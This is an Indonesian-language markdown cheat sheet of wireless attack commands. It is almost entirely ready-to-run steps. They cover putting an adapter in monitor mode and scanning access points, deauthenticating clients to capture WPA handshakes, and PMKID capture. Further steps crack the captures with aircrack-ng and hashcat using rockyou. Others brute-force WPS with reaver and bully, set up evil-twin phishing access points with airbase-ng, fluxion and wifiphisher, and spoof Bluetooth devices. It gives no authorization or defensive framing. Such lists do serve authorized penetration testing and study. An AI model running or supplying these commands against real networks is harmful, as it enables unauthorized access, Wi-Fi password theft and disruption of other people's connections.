# 📡 Wireless Attacks

Butuh **root** & **adapter monitor mode (mon0)**.

### Scan & Recon
```bash
# 1. Cek interface wireless
iwconfig
airmon-ng start wlan0              # → wlan0mon

# 2. Scan WiFi sekitar (pilih satu)
airodump-ng wlan0mon                        # semua AP + client
wash -i wlan0mon                            # WPS-enabled AP
wifite --show-bssid                         # auto-scan
kismet -c wlan0mon                          # GUI real-time
nmap -sn 192.168.1.0/24                     # host hidup setelah konek

# 3. Simpan hasil ke CSV
airodump-ng wlan0mon --output-format csv -w scan
```

### Handshake capture (WPA/WPA2)
```bash
# Terminal 1: fokus ke BSSID target
airodump-ng --bssid AA:BB:CC:DD:EE:FF -c 6 -w hs wlan0mon

# Terminal 2: deauth 1 client agar reconnect
aireplay-ng --deauth 10 -a AA:BB:CC:DD:EE:FF -c 11:22:33:44:55:66 wlan0mon

# Verifikasi
aircrack-ng hs-01.cap
```

### PMKID capture (tanpa client!)
```bash
hcxdumptool -i wlan0mon -o dump.pcapng --enable_status=1
hcxpcapngtool -o hash.hc22000 dump.pcapng
hashcat -m 22000 hash.hc22000 rockyou.txt
```

### WPS attack
```bash
reaver -i wlan0mon -b AA:BB:CC:DD:EE:FF -vv
bully -b AA:BB:CC:DD:EE:FF -c 6 wlan0mon
```

### Evil Twin / Rogue AP
```bash
# Manual
airbase-ng -e "FreeWiFi" -c 6 wlan0mon

# Otomatis (menu interaktif)
fluxion
wifiphisher
```

### Crack handshake
```bash
aircrack-ng -w rockyou.txt hs-01.cap
hashcat -m 22000 hs.hc22000 rockyou.txt
```

### Bluetooth
```bash
bluetoothctl scan on
btlejack -s
spooftooph -i hci0 -n "FakeName"
```
